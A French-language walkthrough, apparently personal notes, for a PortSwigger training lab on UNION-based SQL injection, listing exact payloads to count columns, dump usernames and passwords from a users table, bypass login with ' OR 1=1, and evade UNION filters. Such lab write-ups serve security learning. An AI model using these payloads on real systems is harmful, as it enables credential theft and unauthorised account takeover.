---
icon: database
---

# Attaque UNION — extraire des données d’autres tables

### SQL injection UNION attack, retrieving data from other tables

{% embed url="https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables" %}

**Contexte :** filtre `category` vulnérable à l’injection; la réponse rend les résultats SQL, donc un `UNION SELECT` permet d’injecter et d’afficher des lignes provenant d’autres tables.

**But du lab :** récupérer tous les `username` / `password` depuis la table `users` puis se connecter en tant qu’`administrator`.

#### Étapes (ordre, payloads exacts)

1.  **Déterminer le nombre de colonnes** (si inconnu) :

    ```sql
    ' ORDER BY 1-- -
    ' ORDER BY 2-- -
    ' ORDER BY 3-- -
    ```

    Quand `ORDER BY N` provoque une erreur, le nombre de colonnes < N.
2.  **Valider `UNION`** (même nombre de colonnes que la requête originale) :\
    Exemple si la requête retourne 2 colonnes :

    ```sql
    ' UNION SELECT '1','2'-- -
    ```

    ou avec `NULL` pour colonnes non pertinentes :

    ```sql
    ' UNION SELECT NULL, NULL-- -
    ```
3.  **Extraire `username` / `password`** (adapter le nombre/ordre de colonnes) :\
    Si la requête originale a **2 colonnes** :

    ```sql
    ' UNION SELECT username, password FROM users-- -
    ```

    Si elle a **3 colonnes**, placer `NULL` pour la colonne non utilisée, p.ex. (texte en 2ᵉ position) :

    ```sql
    ' UNION SELECT NULL, username, password FROM users-- -
    ```

    — Si types incompatibles : utiliser `CAST`/`TO_CHAR` ou `NULL` pour forcer compatibilité :

    ```sql
    ' UNION SELECT CAST(username AS CHAR), CAST(password AS CHAR) FROM users-- -
    ```
4. **Vérifier la sortie** — la réponse doit contenir les paires `username`/`password`.
   * Repérer la ligne `administrator` et noter son mot de passe.
   * Utiliser ces identifiants sur la page de login.
5.  **Alternative (si l’exfiltration échoue)** — bypass d’auth par payload :

    ```sql
    ' OR 1=1-- -
    ```

    (moins probant comme preuve que le dump; privilégier l’exfiltration si possible.)

#### Précisions techniques

* Utiliser des constantes distinctes (ou `NULL`) pour repérer quelles colonnes sont affichées.
* Oracle : noms en MAJUSCULES si non-quotés; peut nécessiter `TO_CHAR`.
* MSSQL/MySQL/Postgres : `CAST`/`CONVERT`/`::text` si types différents.
* Si `UNION` bloqué, tester variations d’espacement/commentaires ou fonctions pour reconstruire la chaîne (`CONCAT`, `CHR`/`CHAR`).

#### Impact résumé

* Compromission d’identifiants (administrateur), prise de contrôle applicative, exfiltration/altération de données.
